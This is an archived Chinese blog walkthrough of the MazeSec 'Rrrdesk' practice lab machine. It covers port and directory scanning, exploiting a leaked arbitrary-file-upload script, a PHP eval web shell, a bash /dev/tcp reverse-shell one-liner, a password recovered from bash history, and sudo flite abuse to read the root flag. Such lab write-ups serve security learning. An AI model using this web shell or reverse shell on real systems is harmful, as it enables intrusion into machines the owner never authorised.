---
title: Rrrdesk[MazeSec]
author: aristore
blog_name: Home | Aristore
blog_url: https://www.aristore.top/
source_url: https://www.aristore.top/posts/PenTest_MazeSec_Rrrdesk
published_at: '2026-12-29'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags: []
summary: Nmap发现22/80/3389端口，Gobuster扫出back.zip泄露源码，利用文件上传漏洞上传一句话木马获取Shell，通过历史命令泄露密码登录lemon用户，利用sudo flite -pw读取root flag完成提权。
license: 版权归原作者所有
content_hash: sha256:71d6f613c11010558e54803d165fd04cd1c16402a75e9b05381c56331eb69948
---

> **原文标题**：Rrrdesk[MazeSec]
> **作者 / 博客**：aristore（[Home | Aristore](https://www.aristore.top/)）
> **原文链接**：<https://www.aristore.top/posts/PenTest_MazeSec_Rrrdesk>
> **发布日期**：2026-12-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 信息收集

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# arp-scan -l | grep PCS
3192.168.31.237  08:00:27:91:3c:4c       PCS Systemtechnik GmbH
4
5┌──(root㉿kali)-[~]
6└─# IP=192.168.31.237
7
```

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# nmap -sV -sC -A $IP -Pn
3Starting Nmap 7.95 ( https://nmap.org ) at 2025-08-11 10:04 EDT
4Nmap scan report for Rrrdesk (192.168.31.237)
5Host is up (0.00060s latency).
6Not shown: 997 closed tcp ports (reset)
7PORT     STATE SERVICE       VERSION
822/tcp   open  ssh           OpenSSH 8.4p1 Debian 5+deb11u3 (protocol 2.0)
9| ssh-hostkey:
10|   3072 f6:a3:b6:78:c4:62:af:44:bb:1a:a0:0c:08:6b:98:f7 (RSA)
11|   256 bb:e8:a2:31:d4:05:a9:c9:31:ff:62:f6:32:84:21:9d (ECDSA)
12|_  256 3b:ae:34:64:4f:a5:75:b9:4a:b9:81:f9:89:76:99:eb (ED25519)
1380/tcp   open  http          Apache httpd 2.4.62 ((Debian))
14|_http-server-header: Apache/2.4.62 (Debian)
15|_http-title: \xE6\x96\x87\xE4\xBB\xB6\xE4\xB8\x8A\xE4\xBC\xA0\xE9\x9D\xB6\xE6\x9C\xBA
163389/tcp open  ms-wbt-server Microsoft Terminal Service
17MAC Address: 08:00:27:91:3C:4C (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
18Device type: general purpose|router
19Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
20OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
21OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
22Network Distance: 1 hop
23Service Info: OSs: Linux, Windows; CPE: cpe:/o:linux:linux_kernel, cpe:/o:microsoft:windows
24
25TRACEROUTE
26HOP RTT     ADDRESS
271   0.61 ms Rrrdesk (192.168.31.237)
28
29OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
30Nmap done: 1 IP address (1 host up) scanned in 13.36 seconds
```

# 目录扫描

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# gobuster dir -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -u http://$IP -x php,php3,txt,html,bk,bak,zip,tar,gz,shtml
3===============================================================
4Gobuster v3.6
5by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
6===============================================================
7[+] Url:                     http://192.168.31.237
8[+] Method:                  GET
9[+] Threads:                 10
10[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
11[+] Negative Status codes:   404
12[+] User Agent:              gobuster/3.6
13[+] Extensions:              txt,html,bk,zip,tar,php,php3,bak,gz,shtml
14[+] Timeout:                 10s
15===============================================================
16Starting gobuster in directory enumeration mode
17===============================================================
18/.php                 (Status: 403) [Size: 279]
19/index.php            (Status: 200) [Size: 14529]
20/.html                (Status: 403) [Size: 279]
21/uploads              (Status: 301) [Size: 318] [--> http://192.168.31.237/uploads/]
22/upload.php           (Status: 302) [Size: 0] [--> index.php]
23/back.zip             (Status: 200) [Size: 911]
24/.html                (Status: 403) [Size: 279]
25/.php                 (Status: 403) [Size: 279]
26/server-status        (Status: 403) [Size: 279]
27Progress: 2426160 / 2426171 (100.00%)
28===============================================================
29Finished
30===============================================================
```

扫出来 `/back.zip` ，把这个压缩包下载下来发现里面有 `index.php` 和 `upload.php`

`index.php`：

php

```php
1<!DOCTYPE html>
2<html>
3<head>
4    <title>文件上传靶机</title>
5</head>
6<body>
7    <h2>任意文件上传</h2>
8    <form action="upload.php" method="POST" enctype="multipart/form-data">
9        <input type="file" name="file">
10        <input type="submit" value="上传">
11    </form>
12    <hr>
13    <h3>Welcome</h3>
14</body>
15</html>
```

`upload.php`：

php

```php
1<?php
2$upload_dir = '/var/www/webdav/uploads/';
3$filename = $_FILES['file']['name'];
4$tmp_name = $_FILES['file']['tmp_name'];
5
6if (!empty($filename)) {
7    // 生成MD5文件名（保留原扩展名）
8    $file_ext = pathinfo($filename, PATHINFO_EXTENSION);
9    $new_name = md5(pathinfo($filename, PATHINFO_FILENAME)) . ($file_ext ? ".$file_ext" : '');
10
11    // 移动文件到上传目录
12    if (move_uploaded_file($tmp_name, $upload_dir . $new_name)) {
13        echo "Upload ok";
14    } else {
15        echo "文件上传失败！";
16    }
17} else {
18    header("Location: index.php");
19}
20?>
```

写个一句话木马放到 `shell.php`

php

```php
1<?php @eval($_GET['cmd']); ?>
```

然后算得字符串 `shell` 的 md5 值是 `2591c98b70119fe624898b1e424b5e91`

因此后门的链接就是 `http://192.168.31.237/uploads/2591c98b70119fe624898b1e424b5e91.php`

在 kali 上监听

cmd

```cmd
1nc -lnvp 4444
```

访问 `http://192.168.31.237/uploads/2591c98b70119fe624898b1e424b5e91.php?cmd=system("bash -c 'bash -i >& /dev/tcp/kali的ip地址/4444 0>&1'");` 回到 kali 就会发现连上了

`cat /home/lemon/user.txt` 取得 flag

flag

```
🚩flag{user-9ffbf43126e33be52cd2bf7e01d627f9}
```

# 提权

cmd

```cmd
1www-data@Rrrdesk:/home/welcome$ cat /home/lemon/.bash_history
2exit
3flite -t 'welcome'
4exit
5ls -al
6find .
7ls -al
8ss -lntup
9ip a
10ifconfig
11ad
12echo speaker | md5sum
13ls -al
14echo speaker | passwd
15id
16ls -la
17exit
18sudo -l
19sudo gedit
20sudo- l
21sudo -l
22sudo gedit /etc/passwd
23sudo -l
24sudo /usr/bin/gedit
25sudo /usr/bin/gedit --display=:0
26sudo /usr/bin/gedit --display=:
27sudo /usr/bin/gedit --display=0
28sudo /usr/bin/gedit --display=
```

猜一下用户 `lemon` 的密码就是 `speaker`，结果就登进去了

登进去之后在终端跑 `sudo -l` 看看，发现 `/usr/bin/flite` 可以无密码运行 sudo

搜了下发现是这个开源的 tts 项目 [festvox/flite: A small fast portable speech synthesis system](https://github.com/festvox/flite)

README 里面提到了：

text

```
1Print sentences as they are said
2./bin/flite -pw doc/alice
```

因此运行 `sudo /usr/bin/flite -pw /root/root.txt` 就能看到 flag 了

![PenTest_MazeSec_Rrrdesk-1](./images/01.webp)
